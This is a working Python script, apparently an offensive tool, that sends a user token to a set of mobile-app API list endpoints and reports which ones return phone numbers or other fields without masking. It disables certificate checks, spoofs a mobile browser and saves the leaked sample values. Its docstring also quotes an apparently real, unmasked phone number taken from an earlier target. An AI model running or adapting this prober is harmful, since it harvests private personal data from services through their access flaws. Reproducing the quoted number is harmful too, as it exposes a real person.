#!/usr/bin/env python3
"""Masking differential prober — find the list endpoint that does NOT mask a field.

Why: on one platform `newaddlist` and `lower_user` both returned `138****6447`,
while `sing_user_list` returned `15841470311` + realname in plaintext. The same
field is masked per-endpoint, not globally. This script enumerates candidate
list endpoints with a live member token and reports the mask state per endpoint.

Usage:
  python3 mask_diff_probe.py --base https://host --token <member_token> \
      [--field phone] [--endpoints eps.txt] [--json out.json]

eps.txt: one endpoint path per line (defaults to a built-in list).
Hit predicate: response JSON parses AND contains at least one dict row with the
field. "masked" = any '*' or 'x' in the value.
"""
import argparse, json, sys

import requests, urllib3

urllib3.disable_warnings()

DEFAULT_EPS = """
/api/user/sing_user_list
/api/user/lower_user
/api/user/lower_user1
/api/user/team_list
/api/user/member_list
/api/user/sign_list
/api/user/signlog
/api/user/active_list
/api/user/reward_list
/api/user/invite_list
/api/user/task_list
/api/user/index
/api/index/newaddlist
"""


def find_rows(obj, depth=0):
    """Walk any JSON shape and yield dict rows."""
    if depth > 4:
        return
    if isinstance(obj, list):
        for v in obj:
            yield from find_rows(v, depth + 1)
    elif isinstance(obj, dict):
        yield obj
        for v in obj.values():
            if isinstance(v, (list, dict)):
                yield from find_rows(v, depth + 1)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--base', required=True)
    ap.add_argument('--token', required=True)
    ap.add_argument('--field', default='phone')
    ap.add_argument('--endpoints')
    ap.add_argument('--json')
    ap.add_argument('--timeout', type=float, default=20.0)
    a = ap.parse_args()

    eps = ([l.strip() for l in open(a.endpoints) if l.strip()]
           if a.endpoints else [l.strip() for l in DEFAULT_EPS.strip().splitlines()])
    hdr = {'User-Agent': 'Mozilla/5.0 (Linux; Android 13) Chrome/120 Mobile',
           'Content-Type': 'application/json'}
    sess = requests.Session()
    sess.headers.update(hdr)

    report = []
    for ep in eps:
        rec = {'endpoint': ep}
        try:
            r = sess.post(a.base.rstrip('/') + ep, json={'token': a.token, 'page': 1},
                          verify=False, timeout=a.timeout)
            rec['http'] = r.status_code
            body = r.json()
            rec['code'] = body.get('code')
            rows = [x for x in find_rows(body) if a.field in x]
            vals = [str(x[a.field]) for x in rows if x[a.field] not in (None, '')]
            rec['rows'] = len(rows)
            rec['vals'] = len(vals)
            rec['masked'] = sum(1 for v in vals if '*' in v or 'x' in v.lower())
            rec['unmasked'] = rec['vals'] - rec['masked']
            rec['sample'] = vals[0] if vals else None
            rec['verdict'] = ('UNMASKED' if rec['unmasked'] else
                              'masked' if rec['masked'] else 'empty')
        except Exception as e:  # noqa: BLE001 - transport/parse both mean "not usable"
            rec['error'] = f'{type(e).__name__}: {e}'[:120]
            rec['verdict'] = 'error'
        report.append(rec)
        print(f"{rec['verdict']:<9} {ep:<28} rows={rec.get('rows', 0):<5} "
              f"unmasked={rec.get('unmasked', 0):<5} {rec.get('sample') or ''}")

    hits = [r for r in report if r['verdict'] == 'UNMASKED']
    print(f"\n{len(hits)} unmasked endpoint(s): " + ', '.join(r['endpoint'] for r in hits) if hits
          else '\nno unmasked endpoint found — try more names, or the field is masked globally here')
    if a.json:
        with open(a.json, 'w', encoding='utf-8') as f:
            json.dump(report, f, ensure_ascii=False, indent=2)
        print('saved', a.json)


if __name__ == '__main__':
    sys.exit(main())
